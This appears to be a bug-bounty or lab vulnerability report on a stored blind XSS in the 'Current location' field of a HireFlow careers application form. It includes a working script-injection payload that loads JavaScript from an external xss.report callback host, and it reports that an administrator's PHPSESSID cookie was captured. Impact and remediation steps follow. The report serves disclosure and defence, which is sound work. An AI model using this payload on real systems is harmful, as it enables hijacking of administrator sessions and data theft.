## Title
Blind XSS - HireFlow Careers

## Description
A Stored Blind Cross-Site Scripting (XSS) vulnerability was identified in the HireFlow candidate application process. The Current location field accepts malicious input that is stored and later rendered in the administrative interface. When an administrator accesses the submitted candidate record, the injected JavaScript executes and generates external callbacks through XSS.Report.

**Affected URL:** https://hireflow.pwnedbox.site/apply.php?job=1  
**Administrative URL:** https://hireflow.pwnedbox.site/admin/index.php

## Steps to Reproduce
1. Navigate to the HireFlow careers application page.
2. Insert the supplied XSS payload into the Current location field.
3. Complete the remaining mandatory application fields and submit the form.
4. Access the administrative dashboard and locate the submitted candidate record.
5. Monitor the XSS.Report dashboard for callbacks generated when the candidate information is viewed.

## POC (Proof of Concept)

**Target URL:** https://hireflow.pwnedbox.site/apply.php?job=1

**Affected Functionality:** Candidate application submission and administrative candidate review.

**Injection Point:** Current location.

**Payload:**
```html
'"><script src=https://xss.report/c/hakama6969></script>
```

**Observed Result:**

The candidate application was successfully submitted and subsequently appeared in the administrative dashboard. When the administrator accessed the stored candidate information, the injected JavaScript executed and generated two callbacks on XSS.Report.

The supplied callback records contained the following information:

- **Affected Page:** `https://hireflow.pwnedbox.site/admin/index.php`
- **Referrer:** `https://hireflow.pwnedbox.site/status.php?ref=HF-7701A054`
- **Cookie Information:** A `PHPSESSID` value was recorded by the callback service.
- **Callback Count:** Two callbacks were reported.

These results confirm JavaScript execution in the administrative browser context and exposure of session-cookie information. However, successful session hijacking or unauthorized administrative actions were not demonstrated.

**Screenshot:**

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/14527904-244d-458c-8cd7-ea92d9a98c8b" />

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/b4959ae2-c53d-4134-9074-b141365554de" />

## Impact
An attacker could submit a candidate application containing malicious JavaScript that executes when an administrator reviews the stored application.

Potential consequences include:
- Exposure of information accessible through the administrator's browser.
- Disclosure of session-cookie data if the cookie is accessible to JavaScript.
- Potential unauthorized actions through the administrator's authenticated session.
- Manipulation of content displayed within the administrative interface.

## Remediation
1. Apply context-aware output encoding to candidate-provided values before displaying them in administrative pages.
2. Treat the Current location field and all other application inputs as untrusted data.
3. Prevent submitted content from being interpreted as executable HTML or JavaScript.
4. Use safe templating practices instead of directly inserting user-controlled values into HTML or DOM contexts.
5. Configure session cookies with the `HttpOnly`, `Secure`, and appropriate `SameSite` attributes.
6. Review existing candidate records and safely handle any previously stored malicious content.
